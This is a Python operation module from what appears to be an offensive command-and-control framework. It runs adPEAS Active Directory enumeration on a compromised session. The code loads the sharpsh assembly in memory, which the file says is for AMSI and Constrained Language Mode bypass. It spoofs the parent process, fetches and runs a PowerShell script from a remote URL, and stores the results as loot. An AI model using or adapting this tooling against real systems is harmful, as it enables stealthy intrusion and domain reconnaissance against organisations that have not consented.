"""
ADPeas Operation: Active Directory enumeration via ADPeas.ps1.

Two execution paths:
- run_adpeas: via sharpsh (AMSI/CLM bypass, in-memory)
- run_adpeas_cradle: via PowerShell cradle (in execution.py)
"""

from .base import (
    BaseOperation, save_loot_file,
    execute_assembly_inprocess, parse_process_params, resolve_ppid,
    fmt_assembly,
)


async def run_adpeas(op_id: str, session_id: str, params: dict):
    """Execute adPEAS via sharpsh for AD enumeration (AMSI/CLM bypass).

    Parameters (from action template):
        script_url: URL hosting adPEAS.ps1
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    script_url = params.get("script_url", "").strip()
    if not script_url:
        op.log("No adPEAS.ps1 URL provided", level="error")
        return

    # Locate the sharpsh alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpsh")
    if alias_path is None:
        op.log(
            "sharpsh not found -- install via: armory install sharpsh",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded sharpsh: {alias_path.name} ({len(assembly_data)} bytes)")

    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg.get("process_args", []))
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    # sharpsh args: -u <url> -c <command>
    invoke_cmd = "Invoke-adPEAS"
    arg_list = ["-u", script_url, "-c", invoke_cmd]
    sharpsh_display = f"-u {script_url} -c {invoke_cmd}"
    adpeas_header = fmt_assembly("sharpsh", sharpsh_display, in_process=True)
    op.log(f"[*] {adpeas_header}")

    try:
        result = await execute_assembly_inprocess(
            session,
            assembly=assembly_data,
            arguments=arg_list,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"adPEAS error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "adpeas_sharpsh_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "adPEAS Results (sharpsh)",
                file_path=local,
                description="adPEAS AD enumeration via sharpsh",
                size_bytes=len(output),
            )
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=adpeas_header)
        else:
            op.log("adPEAS executed (no output)")
    except Exception as e:
        op.log(f"adPEAS failed: {e}", level="error")
